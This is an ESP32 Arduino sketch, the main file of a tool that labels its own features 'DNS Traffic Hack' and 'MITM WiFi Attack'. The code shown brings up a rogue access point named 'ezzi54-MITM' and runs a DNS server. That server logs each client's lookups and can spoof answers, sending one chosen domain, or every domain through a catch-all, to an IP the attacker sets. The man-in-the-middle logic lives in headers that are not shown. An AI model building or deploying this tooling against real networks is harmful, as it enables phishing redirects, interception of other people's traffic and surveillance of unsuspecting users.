/*
 * ezzi54 DNS Monitor & Traffic Control v3.2 (ESP32-S3)
 * Multi-file project:
 *   config.h, logger.h, dns_server.h, wifi_manager.h, dns_mode.h, mitm_mode.h
 * Main menu: 1 = DNS Traffic Hack, 2 = MITM WiFi Attack
 */

#include "config.h"
#include "logger.h"
#include "dns_server.h"
#include "wifi_manager.h"
#include "dns_mode.h"
#include "mitm_mode.h"

// ====== تعريف المتغيرات العامة (المعلنة extern في config.h) ======
IPAddress PRIMARY_DNS;
IPAddress FALLBACK_DNS(8, 8, 8, 8);
IPAddress FALLBACK_DNS2(1, 1, 1, 1);

WiFiUDP udp;
WiFiUDP upstreamUdp;
Preferences prefs;

String currentSSID = "";
String currentPass = "";
bool wifiConnected = false;
unsigned long bootTime = 0;

int mode = 0;
String targetDomain = "";
IPAddress targetIP;
String catchAllDomain = "";
IPAddress catchAllIP;
bool catchAllResolved = false;

bool mitmActive = false;
String mitmAPName = "ezzi54-MITM";
String mitmAPPass = "12345678";

// ====== طباعة ======
void printBanner() {
  Serial.println();
  Serial.println("  ███████╗███████╗███████╗██╗███████╗███████╗");
  Serial.println("  ██╔════╝╚══███╔╝╚══███╔╝██║██╔════╝██╔════╝");
  Serial.println("  █████╗    ███╔╝   ███╔╝ ██║███████╗███████╗");
  Serial.println("  ██╔══╝   ███╔╝   ███╔╝  ██║╚════██║╚════██║");
  Serial.println("  ███████╗███████╗███████╗██║███████║███████║");
  Serial.println("  ╚══════╝╚══════╝╚══════╝╚═╝╚══════╝╚══════╝");
  Serial.println("        DNS MONITOR & TRAFFIC CONTROL v3.2");
  Serial.println();
}

void printMainMenu() {
  Serial.println("+------------------------------------------+");
  Serial.println("|        Select Main Feature:              |");
  Serial.println("|  1 = DNS Traffic Hack                    |");
  Serial.println("|  2 = MITM WiFi Attack                    |");
  Serial.println("+------------------------------------------+");
  Serial.println("Type 1 or 2 and press Enter:");
}

void printStatus() {
  Serial.println("System Status:");
  Serial.print("   WiFi STA: ");
  Serial.println(wifiConnected ? "CONNECTED" : "NOT CONNECTED");
  if (wifiConnected) {
    Serial.print("   IP(STA): "); Serial.println(WiFi.localIP());
    Serial.print("   Gateway: "); Serial.println(WiFi.gatewayIP());
    Serial.print("   SSID: "); Serial.println(currentSSID);
    Serial.print("   RSSI: "); Serial.println(WiFi.RSSI());
    Serial.print("   PRIMARY_DNS: "); Serial.println(PRIMARY_DNS);
  }
  if (mitmActive) {
    printAPStatus();
  }
  Serial.print("   DNS Cache size: "); Serial.println(dnsCache.size());
  Serial.print("   Uptime: "); Serial.print((millis() - bootTime) / 1000); Serial.println(" s");
  Serial.print("   Current mode: ");
  switch (mode) {
    case 1: Serial.println("1 (Monitor)"); break;
    case 2: Serial.print("2 (Redirect "); Serial.print(targetDomain);
            Serial.print(" -> "); Serial.println(targetIP); break;
    case 3: Serial.print("3 (Catch-All -> "); Serial.print(catchAllDomain);
            Serial.print(" / "); Serial.println(catchAllIP); break;
    default: Serial.println("Not set");
  }
  Serial.println();
}

// ====== Setup ======
void setup() {
  Serial.begin(SERIAL_BAUD);
  unsigned long usbStart = millis();
  while (!Serial && millis() - usbStart < 5000) { delay(10); }
  delay(300);

  bootTime = millis();
  printBanner();

  WiFi.mode(WIFI_STA);
  WiFi.disconnect(true);
  delay(100);

  prefs.begin("wifi_cfg", false);

  while (true) {
    printMainMenu();
    String choice = readSerialLine();
    String lc = choice;
    lc.toLowerCase();

    if (choice == "1") {
      // ===== DNS Traffic Hack =====
      scanNetworksPrint();

      currentSSID = prefs.getString("ssid", "");
      currentPass = prefs.getString("pass", "");
      if (currentSSID.length() == 0) {
        logWarn("No saved WiFi credentials found.");
        requestWiFiCredentials();
      } else {
        logInfo("Found saved credentials, connecting...");
      }

      if (connectWiFi()) {
        selectDNSMode();
      }
      return;
    } else if (choice == "2") {
      // ===== MITM WiFi Attack =====
      startMITMMode();
      return;
    } else {
      logError("Invalid choice. Enter 1 or 2.");
    }
  }
}

// ====== Loop ======
void loop() {
  // أوامر عامة
  if (Serial.available()) {
    String cmd = Serial.readStringUntil('\n');
    cmd.trim();
    String lc = cmd;
    lc.toLowerCase();

    if (lc == "reset") {
      logWarn("Clearing credentials and restarting...");
      prefs.clear();
      delay(1000);
      ESP.restart();
    } else if (lc == "status") {
      printStatus();
    } else if (lc == "scan") {
      scanNetworksPrint();
    } else if (lc == "test") {
      testInternetConnectivity();
    } else if (lc == "menu") {
      printMainMenu();
    } else if (lc == "back") {
      if (mitmActive) {
        stopMITMMode();
        printMainMenu();
      }
    }
  }

  // إعادة الاتصال التلقائية إذا لم نكن في MITM
  if (!wifiConnected && !mitmActive) {
    if (WiFi.status() != WL_CONNECTED && currentSSID.length() > 0) {
      delay(5000);
      connectWiFi();
      return;
    }
  }

  // ===== خادم DNS (يعمل في الوضعين) =====
  int packetSize = udp.parsePacket();
  if (!packetSize) return;

  uint8_t buf[512];
  int len = udp.read(buf, sizeof(buf));
  if (len < 12) return;

  String domain = parseDomainName(buf, len);
  if (domain.length() == 0) return;

  uint16_t qtype = getQueryType(buf, len);
  IPAddress clientIP = udp.remoteIP();
  unsigned long sec = (millis() - bootTime) / 1000;

  logDNS("[" + String(sec) + "s] [" + clientIP.toString() + "] " + domain + " (type " + String(qtype) + ")");

  if (qtype != 1) {
    forwardDNSQuery(buf, len);
    return;
  }

  if (mode == 1) {
    IPAddress cached;
    if (cacheLookup(domain, cached)) {
      logInfo("Cache Hit: " + cached.toString());
      sendDNSResponse(buf, len, cached);
      return;
    }
    forwardDNSQuery(buf, len);
  } else if (mode == 2) {
    if (domain.equalsIgnoreCase(targetDomain)) {
      logInfo("Redirect -> " + targetIP.toString());
      sendDNSResponse(buf, len, targetIP);
    } else {
      IPAddress cached;
      if (cacheLookup(domain, cached)) {
        logInfo("Cache Hit: " + cached.toString());
        sendDNSResponse(buf, len, cached);
      } else {
        forwardDNSQuery(buf, len);
      }
    }
  } else if (mode == 3) {
    if (catchAllResolved && !domain.equalsIgnoreCase(catchAllDomain)) {
      logInfo("Catch-All -> " + catchAllIP.toString());
      sendDNSResponse(buf, len, catchAllIP);
    } else {
      forwardDNSQuery(buf, len);
    }
  } else {
    forwardDNSQuery(buf, len);
  }
}
